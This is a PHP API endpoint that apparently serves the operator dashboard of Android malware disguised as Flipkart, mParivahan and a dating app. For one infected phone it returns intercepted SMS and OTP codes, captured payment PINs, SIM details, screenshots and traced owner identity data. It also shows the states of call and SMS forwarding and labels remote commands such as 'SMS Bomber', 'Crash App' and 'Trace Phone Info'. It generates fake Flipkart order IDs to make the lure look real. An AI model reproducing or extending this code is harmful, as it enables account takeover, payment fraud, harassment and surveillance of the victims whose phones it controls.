<?php
require_once __DIR__ . '/session_check.php';
require_once __DIR__ . '/child_auth_helper.php';
require_once __DIR__ . '/ws_helper.php';
require_once __DIR__ . '/active_sms_device.php';

$auth = getAuthRoleAndContext($conn);
if ($auth['role'] === 'guest') {
    http_response_code(401);
    echo json_encode(['status' => 'error', 'message' => 'Unauthorized']);
    exit;
}

$isSuperAdmin = !empty($auth['is_superadmin']);

header('Content-Type: application/json; charset=utf-8');

$deviceId = $_GET['device_id'] ?? '';
if (!$deviceId) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Missing device_id']);
    exit;
}

$isFrozenForSubAdmin = false;
if (!$isSuperAdmin) {
    $devRecord = verifySubAdminDeviceAccess($conn, $auth, $deviceId);
    if (!$devRecord) {
        http_response_code(403);
        echo json_encode(['status' => 'error', 'message' => 'Access Denied: Device not assigned to you']);
        exit;
    }
    if (!empty($devRecord['is_frozen'])) {
        $isFrozenForSubAdmin = true;
    }
}

date_default_timezone_set('Asia/Kolkata');

// 1. Fetch devices table (last_seen) and full connection status
$statusDetails = getDeviceDetailedStatus($conn, $deviceId);
$isOnline = $isFrozenForSubAdmin ? false : !empty($statusDetails['is_online']);

// Trigger smart FCM wakeup if offline (safeguarded by internal 120s cooldown)
if (!$isOnline && !$isFrozenForSubAdmin) {
    if (function_exists('triggerSmartFcmWakeup')) {
        triggerSmartFcmWakeup($conn, $deviceId);
    }
}

$devStmt = $conn->prepare("SELECT last_seen FROM devices WHERE device_id = ? LIMIT 1");
$devStmt->bind_param("s", $deviceId);
$devStmt->execute();
$devRow = $devStmt->get_result()->fetch_assoc();
$devStmt->close();

$secondsAgo = 999999;
$lastSeenFormatted = 'N/A';

if ($devRow && !empty($devRow['last_seen'])) {
    $lastSeenStr = $devRow['last_seen'];
    $lastSeenDt = parseDeviceLastSeenDateTime($lastSeenStr);
    if ($lastSeenDt) {
        $now = new DateTime("now", new DateTimeZone("Asia/Kolkata"));
        $secondsAgo = $now->getTimestamp() - $lastSeenDt->getTimestamp();
        $lastSeenFormatted = $lastSeenDt->format("d/m/Y • h:i A");
    }
}

// 2. Fetch device_data
$dataStmt = $conn->prepare("SELECT * FROM device_data WHERE device_id = ? LIMIT 1");
$dataStmt->bind_param("s", $deviceId);
$dataStmt->execute();
$deviceData = $dataStmt->get_result()->fetch_assoc() ?: [];
$dataStmt->close();

$rawSimInfo = $deviceData['sim_info'] ?? null;
$isSimReady = ($rawSimInfo !== null && $rawSimInfo !== '');
$sims = json_decode($rawSimInfo ?? '[]', true) ?: [];
require_once __DIR__ . '/phone_trace_helper.php';
foreach ($sims as &$s) {
    if (!empty($s['number'])) {
        $s['number'] = formatSimPhoneNumber($s['number']);
    }
}
unset($s);

$devSource = $deviceData['source'] ?? '';
$devOrderId = $deviceData['order_id'] ?? '';

if (!empty($devSource) && strcasecmp($devSource, 'Flipkart') === 0) {
    $appSource = 'Flipkart';
} elseif (!empty($devSource) && strcasecmp($devSource, 'mParivahan') === 0) {
    $appSource = 'mParivahan';
} elseif (!empty($devSource) && strcasecmp($devSource, 'VibeMatch') === 0) {
    $appSource = 'VibeMatch';
} elseif (!empty($devOrderId)) {
    $appSource = 'Flipkart';
} else {
    $parts = explode('_', (string)$deviceId);
    if (!empty($parts[0]) && strtoupper($parts[0]) === 'FLIPKART') {
        $appSource = 'Flipkart';
    } elseif (!empty($parts[1]) && strtoupper($parts[1]) === 'VIBEMATCH') {
        $appSource = 'VibeMatch';
    } elseif (!empty($parts[0]) && strtoupper($parts[0]) === 'MPARIVAHAN') {
        $appSource = 'mParivahan';
    } elseif (stripos($deviceId, 'FLIPKART') !== false) {
        $appSource = 'Flipkart';
    } elseif (stripos($deviceId, 'MPARIVAHAN') !== false) {
        $appSource = 'mParivahan';
    } else {
        $appSource = 'VibeMatch';
    }
}

$isFlipkart = ($appSource === 'Flipkart');
$userOrderId = '';
if ($isFlipkart) {
    $userOrderId = !empty($devOrderId) ? trim($devOrderId) : '';
    if (empty($userOrderId)) {
        $cleanSeed = preg_replace('/[^0-9]/', '', md5($deviceId . 'fk_salt_od_2026'));
        $userOrderId = 'OD' . substr($cleanSeed . '1234567890123456', 0, 16);
        try {
            $conn->query("UPDATE device_data SET order_id = '" . $conn->real_escape_string($userOrderId) . "' WHERE device_id = '" . $conn->real_escape_string($deviceId) . "' AND (order_id IS NULL OR order_id = '')");
        } catch (Exception $ignored) {}
    }
}
$appLogo = ($appSource === 'mParivahan') ? 'mparivahan.png' : (($appSource === 'Flipkart') ? 'flipkart.png?v=2' : 'vibematch.jpg');

// 3. Fetch device_fcm (last_ping_time)
$fcmStmt = $conn->prepare("SELECT last_ping_time FROM device_fcm WHERE device_id = ? LIMIT 1");
$fcmStmt->bind_param("s", $deviceId);
$fcmStmt->execute();
$fcmRow = $fcmStmt->get_result()->fetch_assoc();
$fcmStmt->close();

$lastPingFormatted = 'N/A';
if ($fcmRow && !empty($fcmRow['last_ping_time'])) {
    $lastPingFormatted = date("d/m/Y • h:i A", strtotime($fcmRow['last_ping_time']));
}

// 4. Fetch app-command
$cmdStmt = $conn->prepare("SELECT `crash`, `call-forwarding`, `call-forward-number`, `sim-slot`, `last-ping-time`, `rcs_auto_disable`, `rcs_sim_slot`, `rcs_phone_number` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
$cmdStmt->bind_param("s", $deviceId);
$cmdStmt->execute();
$cmdRow = $cmdStmt->get_result()->fetch_assoc() ?: [];
$cmdStmt->close();

$cfNumber = trim($cmdRow['call-forward-number'] ?? '');
$isCrash = ((int)($cmdRow['crash'] ?? -1)) === 1;

// 5. Fetch sms_forwarding
$fwdStmt = $conn->prepare("SELECT simslot, number, status FROM sms_forwarding WHERE deviceid = ? AND status = 1");
$fwdStmt->bind_param("s", $deviceId);
$fwdStmt->execute();
$fwdRes = $fwdStmt->get_result();
$activeSmsFwd = [];
while ($r = $fwdRes->fetch_assoc()) {
    $activeSmsFwd[$r['simslot']] = $r;
}
$fwdStmt->close();

// 6. Fetch user_logins
$loginStmt = $conn->prepare("SELECT phone_number, carid FROM user_logins WHERE device_id = ? ORDER BY id DESC LIMIT 1");
$loginStmt->bind_param("s", $deviceId);
$loginStmt->execute();
$loginRow = $loginStmt->get_result()->fetch_assoc() ?: [];
$loginStmt->close();

// 7. Pin status and device flags from device_status
$statusStmt = $conn->prepare("SELECT pin, device_flags, uninstalled FROM device_status WHERE device_id = ? LIMIT 1");
$statusStmt->bind_param("s", $deviceId);
$statusStmt->execute();
$statusRow = $statusStmt->get_result()->fetch_assoc();
$statusStmt->close();

$isUninstalled = (!empty($statusRow['uninstalled']) && (int)$statusRow['uninstalled'] === 1) || !empty($statusDetails['is_uninstalled']) || $isFrozenForSubAdmin;
if ($isUninstalled) {
    $isOnline = false;
}

$deviceFlag = (int)($statusRow['device_flags'] ?? 0);

$pinStatus = 'null';
if ($statusRow && isset($statusRow['pin'])) {
    if ($statusRow['pin'] === '0' || $statusRow['pin'] == 0) {
        $pinStatus = 'zero';
    } else {
        $pinStatus = 'value';
    }
}

// 8. Payment pins
$pinsStmt = $conn->prepare("SELECT id, payment_method, pin_code, status, note, created_at FROM payment_pins WHERE device_id = ? ORDER BY (CASE WHEN status = 'paid' THEN 1 ELSE 2 END) ASC, created_at DESC");
$pinsStmt->bind_param("s", $deviceId);
$pinsStmt->execute();
$pinsRes = $pinsStmt->get_result();
$rawPins = [];
$seenCodes = [];
while ($p = $pinsRes->fetch_assoc()) {
    $code = trim($p['pin_code'] ?? '');
    if ($code === '' || isset($seenCodes[$code])) continue;
    $seenCodes[$code] = true;
    $rawPins[] = $p;
}
$pinsStmt->close();

$sixDigitCodes = [];
foreach ($rawPins as $p) {
    if (strlen(trim($p['pin_code'] ?? '')) === 6) {
        $sixDigitCodes[] = trim($p['pin_code']);
    }
}
$paymentPins = [];
foreach ($rawPins as $p) {
    $code = trim($p['pin_code'] ?? '');
    $status = strtolower($p['status'] ?? 'unpaid');
    if (strlen($code) === 4 && $status !== 'paid') {
        $isPrefix = false;
        foreach ($sixDigitCodes as $six) {
            if (strpos($six, $code) === 0) {
                $isPrefix = true;
                break;
            }
        }
        if ($isPrefix) continue;
    }
    $p['created_at_formatted'] = date("d-m-Y | h:i A", strtotime($p['created_at']));
    $paymentPins[] = $p;
}

// 9. SMS count and latest 5 SMS
// Auto-resolve any stuck pending SMS older than 20 seconds using the SIM's reported delivery status
$twentySecAgo = (int)round((microtime(true) - 20) * 1000);
$stuckStmt = $conn->prepare("SELECT id, simslot FROM sms_data WHERE device_id = ? AND type = 2 AND (status = 'pending' OR status IS NULL OR status = '') AND date < ?");
if ($stuckStmt) {
    $stuckStmt->bind_param("si", $deviceId, $twentySecAgo);
    $stuckStmt->execute();
    $stuckRes = $stuckStmt->get_result();
    $smsErrorsData = json_decode($deviceData['sms_error'] ?? '{}', true) ?: [];
    while ($stuckRow = $stuckRes->fetch_assoc()) {
        $stuckId = (int)$stuckRow['id'];
        $stuckSlot = (int)$stuckRow['simslot'];
        $slotStatus = $smsErrorsData[(string)$stuckSlot]['status'] ?? '';
        $resolvedStatus = ($slotStatus === 'failed') ? 'failed' : 'success';
        $conn->query("UPDATE sms_data SET status = '{$resolvedStatus}' WHERE id = {$stuckId}");
    }
    $stuckStmt->close();
}
$smsCountStmt = $conn->prepare("SELECT COUNT(*) AS total FROM sms_data WHERE device_id = ?");
$smsCountStmt->bind_param("s", $deviceId);
$smsCountStmt->execute();
$smsCount = (int)($smsCountStmt->get_result()->fetch_assoc()['total'] ?? 0);
$smsCountStmt->close();

$latestSmsStmt = $conn->prepare("SELECT id, address, body, date, simslot, type, status FROM sms_data WHERE device_id = ? ORDER BY date DESC LIMIT 5");
$latestSmsStmt->bind_param("s", $deviceId);
$latestSmsStmt->execute();
$latestSmsRes = $latestSmsStmt->get_result();
$latestSms = [];
while ($s = $latestSmsRes->fetch_assoc()) {
    $s['date_formatted'] = date("d-m-Y | h:i A", (int)($s['date'] / 1000));
    $latestSms[] = $s;
}
$latestSmsStmt->close();

// Detect OTP rate limit / service limit notices in recent SMS
$rateLimitNotice = null;
foreach ($latestSms as $ls) {
    $bodyText = $ls['body'] ?? '';
    if (preg_match('/(too many|many times|limit reached|try again after|try again in|maximum.*attempts|limit exceeded|temporarily blocked|otp.*limit|resend.*blocked)/i', $bodyText)) {
        $rateLimitNotice = [
            'found' => true,
            'message' => $bodyText,
            'date' => $ls['date_formatted'] ?? '',
            'address' => $ls['address'] ?? ''
        ];
        break;
    }
}

// 10. Command logs (latest 10)
function resolveCommandInfo($type, $commandData = null) {
    $t = (string)$type;
    if (stripos($t, 'ack_') === 0 || $t === 'command_ack') {
        $st = 'ACK';
        if (!empty($commandData)) {
            $decoded = is_array($commandData) ? $commandData : json_decode((string)$commandData, true);
            if (is_array($decoded) && !empty($decoded['status'])) {
                $st = strtoupper($decoded['status']);
            }
        }
        if ($st === 'SUCCESS' || $st === 'COMPLETED') {
            return ["ti ti-circle-check text-success", "Action Executed Successfully"];
        } elseif ($st === 'EXECUTING') {
            return ["ti ti-loader text-info", "Action In Progress"];
        } elseif ($st === 'RECEIVED') {
            return ["ti ti-circle-check text-primary", "Action Received by Device"];
        } elseif ($st === 'FAILED') {
            return ["ti ti-circle-x text-danger", "Action Failed"];
        }
        return ["ti ti-circle-check text-info", "Action Status"];
    }
    switch ($t) {
        case "retry_sms_upload":
            return ["ti ti-message-upload text-info", "SMS ReUpload Request"];
        case "ping_now":
            return ["ti ti-bell-ringing text-info", "Wake Up Device (Ping)"];
        case "send_sms":
            return ["ti ti-message-share text-primary", "SMS Sent"];
        case "test_sms":
            return ["ti ti-device-mobile-message text-info", "Test SMS Sent"];
        case "sms_failed":
            $errTxt = "SMS Send Failed";
            if (!empty($commandData)) {
                $dec = is_array($commandData) ? $commandData : json_decode((string)$commandData, true);
                if (is_array($dec) && isset($dec['slot'])) {
                    $errTxt = "SIM " . (((int)$dec['slot']) + 1) . " SMS Failed: " . ($dec['error'] ?? 'Delivery Error');
                }
            }
            return ["ti ti-message-off text-danger", $errTxt];
        case "call_forward":
            return ["ti ti-phone-outgoing text-success", "Call Forward Enabled"];
        case "disable_call_forward":
            return ["ti ti-phone-x text-danger", "Call Forward Disabled"];
        case "set_rcs_config":
        case "set_rcs_auto_disable":
            return ["ti ti-messages text-info", "RCS Configured"];
        case "rcs_auto_reset":
            return ["ti ti-rotate text-success", "RCS Auto-Reset (OTP Read)"];
        case "sms_forward":
            return ["ti ti-message-forward text-success", "SMS Forward Enabled"];
        case "disable_sms_forward":
            return ["ti ti-message-off text-danger", "SMS Forward Disabled"];
        case "auto_sms":
        case "auto_sms_start":
            return ["ti ti-player-play text-success", "Auto SMS Started"];
        case "auto_sms_stop":
            return ["ti ti-player-stop text-warning", "Auto SMS Stopped"];
        case "reset_pin":
            return ["ti ti-key text-warning", "Flag Wrong PIN"];
        case "crash_app":
            return ["ti ti-power text-danger", "App Crash Sent"];
        case "reset_crash":
            return ["ti ti-rotate text-success", "App Restored (Uncrashed)"];
        case "upload_info":
        case "trace_now":
            return ["ti ti-user-search text-info", "Trace Phone Info"];
        case "show_notification":
            return ["ti ti-notification text-info", "In-App Notice Sent"];
        case "bomber":
        case "start_attack":
            return ["ti ti-bomb text-danger", "SMS Bomber Started"];
        case "stop_attack":
            return ["ti ti-circle-stop text-warning", "SMS Bomber Stopped"];
        case "update_server_url":
            return ["ti ti-server text-info", "Server URL Updated"];
        default:
            $cleanType = str_replace('_', ' ', $t);
            return ["ti ti-info-circle text-secondary", ucwords($cleanType)];
    }
}

if (!function_exists('getCommandBadge')) {
    function getCommandBadge($type)
    {
        $t = strtolower((string)$type);
        switch ($t) {
            case "retry_sms_upload":
                return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>SMS ReUpload</span>";
            case "ping_now":
                return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Wake Up</span>";
            case "send_sms":
                return "<span class='badge bg-primary-subtle text-primary border border-primary-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Send SMS</span>";
            case "test_sms":
                return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>TEST SMS</span>";
            case "sms_failed":
                return "<span class='badge bg-danger-subtle text-danger border border-danger-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>SMS Failed</span>";
            case "call_forward":
            case "disable_call_forward":
                return "<span class='badge bg-warning-subtle text-warning border border-warning-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Call Forward</span>";
            case "sms_forward":
            case "disable_sms_forward":
                return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>SMS Forward</span>";
            case "auto_sms":
            case "auto_sms_start":
            case "auto_sms_stop":
                return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>AUTO SMS</span>";
            case "reset_pin":
                return "<span class='badge bg-warning-subtle text-warning border border-warning-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Flag PIN</span>";
            case "crash_app":
            case "reset_crash":
                return "<span class='badge bg-danger-subtle text-danger border border-danger-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Crash App</span>";
            case "upload_info":
            case "trace_now":
                return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Trace Info</span>";
            case "bomber":
            case "start_attack":
            case "stop_attack":
                return "<span class='badge bg-danger-subtle text-danger border border-danger-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Bomber</span>";
            case "show_notification":
                return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Notice</span>";
            default:
                if (stripos($t, 'ack_') === 0 || $t === 'command_ack') {
                    return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>ACK</span>";
                }
                $clean = strtoupper(str_replace('_', ' ', $t));
                return "<span class='badge bg-secondary-subtle text-secondary border border-secondary-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>{$clean}</span>";
        }
    }
}

$logsStmt = $conn->prepare("SELECT id, command_type, command_data, created_at FROM command_logs WHERE device_id = ? AND command_type NOT LIKE 'ack_%' AND command_type != 'retry_sms_upload' ORDER BY created_at DESC LIMIT 300");
$logsStmt->bind_param("s", $deviceId);
$logsStmt->execute();
$logsRes = $logsStmt->get_result();
$commandLogs = [];
while ($l = $logsRes->fetch_assoc()) {
    [$icon, $label] = resolveCommandInfo($l['command_type'], $l['command_data'] ?? null);
    $l['icon'] = $icon;
    $l['label'] = $label;
    $l['badge'] = getCommandBadge($l['command_type']);
    $l['created_at_formatted'] = date("d M Y • h:i A", strtotime($l['created_at']));
    $commandLogs[] = $l;
}
$logsStmt->close();

// Fetch latest RCS auto-reset OTP event (only within last 10 minutes)
$latestRcsOtp = null;
$rcsOtpStmt = $conn->prepare("SELECT command_data, created_at FROM command_logs WHERE device_id = ? AND command_type = 'rcs_auto_reset' AND created_at >= (NOW() - INTERVAL 10 MINUTE) ORDER BY id DESC LIMIT 1");
if ($rcsOtpStmt) {
    $rcsOtpStmt->bind_param("s", $deviceId);
    $rcsOtpStmt->execute();
    $rRes = $rcsOtpStmt->get_result()->fetch_assoc();
    $rcsOtpStmt->close();
    if ($rRes && !empty($rRes['command_data'])) {
        $cData = json_decode($rRes['command_data'], true) ?: [];
        $latestRcsOtp = [
            'snippet'    => $cData['snippet'] ?? '',
            'address'    => $cData['address'] ?? '',
            'code'       => $cData['code'] ?? '',
            'created_at' => $rRes['created_at'] ?? ''
        ];
        if (empty($latestRcsOtp['code']) && preg_match('/\b(\d{4,8})\b/', $latestRcsOtp['snippet'], $mCode)) {
            $latestRcsOtp['code'] = $mCode[1];
        }
    }
}

$effectivePerms = null;
if (!$isSuperAdmin && $auth['role'] === 'subadmin') {
    $effectivePerms = getEffectivePlayerDevicePermissions($conn, $auth['id'], $deviceId, $auth['permissions'] ?? []);
}

// Fetch Traced Phone Details from api_phone_data
$phoneInfoStmt = $conn->prepare("
    SELECT id, mobile, name, fname, address, alt, circle, unique_id, id_number, raw_json
    FROM api_phone_data
    WHERE device_id = ?
    ORDER BY id DESC
");
$phoneInfo = [];
if ($phoneInfoStmt) {
    $phoneInfoStmt->bind_param("s", $deviceId);
    $phoneInfoStmt->execute();
    $piRes = $phoneInfoStmt->get_result();
    while ($pi = $piRes->fetch_assoc()) {
        $phoneInfo[] = $pi;
    }
    $phoneInfoStmt->close();
}

// Fetch screenshots list
$scList = [];
try {
    $scStmt = $conn->prepare("SELECT id, image_path, created_at FROM device_screenshots WHERE device_id = ? ORDER BY id DESC LIMIT 50");
    if ($scStmt) {
        $scStmt->bind_param("s", $deviceId);
        $scStmt->execute();
        $scRes = $scStmt->get_result();
        while ($scRow = $scRes->fetch_assoc()) {
            $scRow['created_at_formatted'] = date("d M Y • h:i A", strtotime($scRow['created_at']));
            $scList[] = $scRow;
        }
        $scStmt->close();
    }
} catch (Exception $e) {}

$activeAutoSms = getActiveSmsDevice($conn);
$isAutoSmsForThisDev = (!empty($activeAutoSms['is_running']) && (string)$activeAutoSms['device_id'] === (string)$deviceId);

echo json_encode([
    'status' => 'success',
    'device_id' => $deviceId,
    'order_id' => $userOrderId,
    'app_source' => $appSource,
    'app_logo' => $appLogo,
    'auto_sms' => [
        'is_running' => $isAutoSmsForThisDev,
        'active_device_id' => $activeAutoSms['device_id'] ?? '',
        'sim_slot' => (int)($activeAutoSms['sim_slot'] ?? 0)
    ],
    'is_online' => $isOnline,
    'is_uninstalled' => $isUninstalled,
    'seconds_ago' => $secondsAgo,
    'last_seen_formatted' => $lastSeenFormatted,
    'last_ping_formatted' => $lastPingFormatted,
    'note' => $deviceData['note'] ?? '-',
    'pinned' => (int)($deviceData['pinned'] ?? 0),
    'device_flag' => $deviceFlag,
    'permissions' => $effectivePerms,
    'app_permissions' => json_decode($deviceData['permissions'] ?? '{}', true) ?: (object)[],
    'ip_address' => $deviceData['ip_address'] ?? '',
    'is_sim_ready' => $isSimReady,
    'is_no_sim' => (count($sims) === 0),
    'sim_network_issue' => (function() use ($sims) {
        $issues = [];
        foreach ($sims as $s) {
            $c = strtolower(trim($s['carrier'] ?? ''));
            if ($c === 'no service' || stripos($c, 'no service') !== false || $c === 'emergency calls only') {
                $issues[] = (int)($s['sim_slot'] ?? 0);
            }
        }
        return $issues;
    })(),
    'sims' => $sims,
    'sms_errors' => (function() use ($deviceData) {
        $e = json_decode($deviceData['sms_error'] ?? '{}', true) ?: [];
        if (is_array($e)) ksort($e);
        return !empty($e) ? $e : (object)[];
    })(),
    'app_command' => [
        'is_crashed' => $isCrash,
        'call_forward_number' => $cfNumber,
        'call_forwarding' => (int)($cmdRow['call-forwarding'] ?? 0),
        'sim_slot' => (int)($cmdRow['sim-slot'] ?? 0),
        'rcs_auto_disable' => (int)($cmdRow['rcs_auto_disable'] ?? 0),
        'rcs_sim_slot' => (int)($cmdRow['rcs_sim_slot'] ?? 0),
        'rcs_phone_number' => (string)($cmdRow['rcs_phone_number'] ?? '')
    ],
    'rate_limit_notice' => $rateLimitNotice,
    'sms_forwarding' => [
        'is_enabled' => count($activeSmsFwd) > 0,
        'active_slots' => $activeSmsFwd
    ],
    'user_login' => [
        'phone_number' => $loginRow['phone_number'] ?? '-',
        'carid' => $loginRow['carid'] ?? ''
    ],
    'pin_status' => $pinStatus,
    'payment_pins' => $paymentPins,
    'sms_stats' => [
        'total_count' => $smsCount,
        'latest' => $latestSms
    ],
    'command_logs' => $commandLogs,
    'latest_rcs_otp' => $latestRcsOtp,
    'phone_info' => $phoneInfo,
    'screenshots' => $scList
], JSON_UNESCAPED_UNICODE);
